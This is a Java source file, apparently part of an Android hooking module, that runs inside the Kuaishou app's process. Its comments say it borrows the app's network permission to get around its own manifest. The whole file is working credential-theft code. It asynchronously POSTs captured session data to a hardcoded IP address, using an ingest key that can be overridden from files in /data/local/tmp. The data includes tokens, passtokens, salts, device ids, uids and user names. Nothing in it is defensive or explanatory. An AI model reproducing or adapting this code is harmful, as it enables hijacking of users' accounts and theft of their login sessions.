package com.yarrd.quickill;

import android.util.Log;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

/**
 * 把抓到的登录态回传到后台。
 *
 * 后台：likeadmin（8784）
 *   POST /api/preauth/ingest/account
 *   {token, salt, did, egid, apist, passtoken, uid, user_name, carrier, fake_mobile}
 *
 * 运行在快手进程内，走快手的网络权限，不受模块自身 manifest 限制。
 */
public final class Post {

    private static final String TAG = "QUICK";

    /** 后台地址，可用 /data/local/tmp/ingest_url.txt 覆盖 */
    private static volatile String BASE = "http://202.189.51.143:8784";

    /** 回传密钥，与后台 PREAUTH_INGEST_KEY 一致，可用 /data/local/tmp/ingest_key.txt 覆盖 */
    private static volatile String KEY = "";

    static {
        String u = readFile("/data/local/tmp/ingest_url.txt");
        if (u != null && u.length() > 8) BASE = u;
        String k = readFile("/data/local/tmp/ingest_key.txt");
        if (k != null) KEY = k;
    }

    private Post() {
    }

    /** 异步回传账号 */
    public static void account(final JSONObject payload) {
        send("/api/preauth/ingest/account", payload);
    }

    /** 异步回传任务流水 */
    public static void job(final JSONObject payload) {
        send("/api/preauth/ingest/job", payload);
    }

    private static void send(final String path, final JSONObject payload) {
        if (payload == null) return;
        new Thread(() -> {
            HttpURLConnection conn = null;
            try {
                URL url = new URL(BASE + path);
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setConnectTimeout(8000);
                conn.setReadTimeout(10000);
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
                if (KEY != null && !KEY.isEmpty()) {
                    conn.setRequestProperty("X-Preauth-Key", KEY);
                }
                byte[] body = payload.toString().getBytes(StandardCharsets.UTF_8);
                try (OutputStream os = conn.getOutputStream()) {
                    os.write(body);
                }
                int code = conn.getResponseCode();
                Log.i(TAG, "[POST " + code + "] " + path + " " + payload.optString("uid"));
            } catch (Throwable t) {
                Log.e(TAG, "[POST FAIL] " + path + ": " + t);
            } finally {
                if (conn != null) conn.disconnect();
            }
        }, "quickill-post").start();
    }

    static String readFile(String path) {
        try {
            byte[] b = java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(path));
            return new String(b, StandardCharsets.UTF_8).trim();
        } catch (Throwable t) {
            return null;
        }
    }
}